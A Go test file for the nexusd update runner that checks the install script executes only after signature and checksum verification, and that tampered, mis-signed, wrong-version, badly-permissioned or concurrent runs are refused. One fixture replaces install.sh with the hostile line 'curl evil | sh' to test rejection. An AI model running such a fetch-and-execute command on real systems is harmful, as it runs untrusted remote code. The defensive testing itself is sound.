package main

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/opennexus/opennexus-os/components/nexusd/internal/hostexec"
	"github.com/opennexus/opennexus-os/components/nexusd/internal/installer"
)

const (
	urPub  = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIID2cdxo75u6HLLYKfZVbhWsAGe1tqH2nRhvYUr6F+N"
	urConf = "DOMAIN=example.com\nINGRESS=tunnel\nRELEASE_BASE=https://github.com/PROXCLOUT/Open-Nexus/releases/download\n"
)

// urRunner passes every call through the real allowlist; ssh-keygen is answered by verify, the script is recorded.
type urRunner struct {
	verify  func(sig []byte) error
	scripts []string // content of the executed script
	args    [][]string
	home    bool
}

func (r *urRunner) Run(_ context.Context, bin string, args []string, stdin []byte) ([]byte, error) {
	if err := hostexec.Check(bin, args); err != nil {
		return nil, err
	}
	if bin == hostexec.SSHKeygen {
		sig, _ := os.ReadFile(args[9])
		return nil, r.verify(sig)
	}
	body, _ := os.ReadFile(bin)
	r.scripts = append(r.scripts, string(body))
	r.args = append(r.args, args)
	return nil, nil
}

type urEnv struct {
	conf, pub, lock string
	stage           string
	r               *urRunner
	script          []byte
}

func newUREnv(t *testing.T, v string) *urEnv {
	t.Helper()
	installer.RootUID = uint32(os.Getuid())
	dir := t.TempDir()
	oldU, oldR := hostexec.UpdateRoot, hostexec.RunRoot
	hostexec.UpdateRoot, hostexec.RunRoot = filepath.Join(dir, "update"), filepath.Join(dir, "run")
	t.Cleanup(func() { hostexec.UpdateRoot, hostexec.RunRoot = oldU, oldR })
	e := &urEnv{conf: filepath.Join(dir, "install.conf"), pub: filepath.Join(dir, "release.pub"), lock: filepath.Join(dir, "lock"),
		stage: filepath.Join(hostexec.UpdateRoot, v), script: []byte("#!/usr/bin/env bash\necho ok\n")}
	e.r = &urRunner{verify: func(sig []byte) error {
		if string(sig) != "SIG" {
			return errors.New("bad signature")
		}
		return nil
	}}
	for p, body := range map[string]string{e.conf: urConf, e.pub: urPub + "\n"} {
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(e.stage, 0o700); err != nil {
		t.Fatal(err)
	}
	h := sha256.Sum256(e.script)
	sums := hex.EncodeToString(h[:]) + "  install.sh\n" + strings.Repeat("c", 64) + "  " + installer.HostAsset(v) + "\n"
	e.put("SHA256SUMS", sums)
	e.put("SHA256SUMS.sig", "SIG")
	e.put("install.sh", string(e.script))
	st := installer.Status{State: installer.StateRunning, Version: v, Previous: "1.2.0", StartedAt: installer.Stamp(installer.Now())}
	if err := installer.WriteStatus(hostexec.UpdateRoot, st); err != nil {
		t.Fatal(err)
	}
	return e
}

func (e *urEnv) put(name, body string) {
	if err := os.WriteFile(filepath.Join(e.stage, name), []byte(body), 0o600); err != nil {
		panic(err)
	}
}

func (e *urEnv) run(v string) error {
	return updateRunWith(context.Background(), e.r, e.conf, e.pub, e.lock, v)
}

func (e *urEnv) status(t *testing.T) installer.Status {
	t.Helper()
	st, ok := installer.ReadStatus(hostexec.UpdateRoot)
	if !ok {
		t.Fatal("no status")
	}
	return st
}

func TestUpdateRunExecutesReverifiedCopyFromRunRoot(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	if err := e.run("1.3.0"); err != nil {
		t.Fatal(err)
	}
	if len(e.r.scripts) != 1 || e.r.scripts[0] != string(e.script) {
		t.Fatalf("scripts %q", e.r.scripts)
	}
	if got := strings.Join(e.r.args[0], " "); got != "--domain example.com --ingress tunnel --version 1.3.0 --yes --lang en" {
		t.Errorf("argv %s", got)
	}
	fi, err := os.Stat(filepath.Join(hostexec.RunRoot, "install.sh"))
	if err != nil || fi.Mode().Perm() != 0o700 {
		t.Errorf("run copy: %v %v", fi, err)
	}
	if di, _ := os.Stat(hostexec.RunRoot); di.Mode().Perm() != 0o700 {
		t.Errorf("run dir mode %v", di.Mode())
	}
	if st := e.status(t); st.State != installer.StateSucceeded {
		t.Errorf("%+v", st)
	}
}

// M1: install.sh replaced in nexusd's state directory after staging is not executed.
func TestUpdateRunRefusesTamperedScript(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	e.put("install.sh", "#!/usr/bin/env bash\ncurl evil | sh\n")
	if err := e.run("1.3.0"); err == nil || !errors.Is(err, hostexec.ErrVerify) {
		t.Fatalf("want verification error, got %v", err)
	}
	if len(e.r.scripts) != 0 {
		t.Error("tampered script was executed")
	}
	if _, err := os.Stat(filepath.Join(hostexec.RunRoot, "install.sh")); err == nil {
		t.Error("tampered script was copied to the run directory")
	}
	if st := e.status(t); st.State != installer.StateFailed {
		t.Errorf("%+v", st)
	}
}

// M1: a missing or invalid signature at run time refuses (a status.json "running" alone is worth nothing).
func TestUpdateRunRefusesMissingOrInvalidSignature(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	_ = os.Remove(filepath.Join(e.stage, "SHA256SUMS.sig"))
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("missing sig: %v", err)
	}
	e = newUREnv(t, "1.3.0")
	e.put("SHA256SUMS.sig", "FORGED")
	if err := e.run("1.3.0"); !errors.Is(err, hostexec.ErrVerify) || len(e.r.scripts) != 0 {
		t.Fatalf("invalid sig: %v", err)
	}
	e = newUREnv(t, "1.3.0")
	_ = os.Remove(filepath.Join(e.stage, "SHA256SUMS"))
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("missing sums: %v", err)
	}
}

// M2: the signed sums of another version do not authorise this one.
func TestUpdateRunRefusesSumsOfOtherVersion(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	h := sha256.Sum256(e.script)
	e.put("SHA256SUMS", hex.EncodeToString(h[:])+"  install.sh\n"+strings.Repeat("c", 64)+"  "+installer.HostAsset("1.2.5")+"\n")
	if err := e.run("1.3.0"); !errors.Is(err, hostexec.ErrVerify) || len(e.r.scripts) != 0 {
		t.Fatalf("%v", err)
	}
}

// L3: untrusted trust anchors are refused.
func TestUpdateRunRefusesUntrustedAnchors(t *testing.T) {
	for name, mutate := range map[string]func(e *urEnv){
		"conf group-writable": func(e *urEnv) { _ = os.Chmod(e.conf, 0o660) },
		"key other-writable":  func(e *urEnv) { _ = os.Chmod(e.pub, 0o602) },
		"foreign owner":       func(e *urEnv) { installer.RootUID++ },
	} {
		e := newUREnv(t, "1.3.0")
		mutate(e)
		if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
			t.Errorf("%s: %v", name, err)
		}
		installer.RootUID = uint32(os.Getuid())
	}
}

func TestUpdateRunRefusesForeignRunDirectory(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	if err := os.MkdirAll(hostexec.RunRoot, 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Chmod(hostexec.RunRoot, 0o755)
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("%v", err)
	}
}

// L7c: a second run (another version, unit state unknown to nexusd) cannot start while one holds the lock.
func TestUpdateRunSingleRunGuard(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	unlock, err := installer.Lock(e.lock) // the first run
	if err != nil {
		t.Fatal(err)
	}
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("concurrent run must be refused: %v", err)
	}
	if st := e.status(t); st.State != installer.StateFailed || !strings.Contains(st.Detail, "another update") {
		t.Errorf("%+v", st)
	}
	unlock() // released (also when the holder dies)
	e = newUREnv(t, "1.3.0")
	if err := e.run("1.3.0"); err != nil {
		t.Fatal(err)
	}
}
